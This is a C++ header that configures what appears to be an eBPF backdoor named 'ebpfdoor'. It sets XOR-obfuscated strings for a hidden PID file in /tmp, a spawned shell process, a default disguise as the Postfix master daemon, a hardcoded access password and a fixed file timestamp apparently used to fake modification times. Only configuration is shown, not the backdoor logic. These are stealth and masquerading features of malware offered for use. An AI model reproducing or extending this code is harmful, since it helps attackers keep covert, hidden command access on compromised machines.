#pragma once

#include "mdk_v0.1.0.hpp"

// ------------------[CONFIG]---------------------

#define PROCESS_NAME MDK_PRNG_XOR_OBFA("ebpfdoor")
// #define PID_PATH MDK_PRNG_XOR_OBFA("/tmp/.bpf.pid").c_str()
#define FORK_PROCESS_NAME MDK_PRNG_XOR_OBFA("ebpfshell")

// -----------------------------------------------

#ifndef PID_PATH
#define PID_PATH MDK_PRNG_XOR_OBFA("/tmp/.door.pid").c_str()
#endif

#ifndef FILE_AM_TIME
#define FILE_AM_TIME 1225394236
#endif

#ifndef FORK_PROCESS_NAME
#define FORK_PROCESS_NAME MDK_PRNG_XOR_OBFA("/usr/libexec/postfix/master")
#endif

#ifndef PASSWORD
#define PASSWORD MDK_PRNG_XOR_OBFA("justforfun")
#endif

#ifndef MAX_CMD_LEN
#define MAX_CMD_LEN 1024
#endif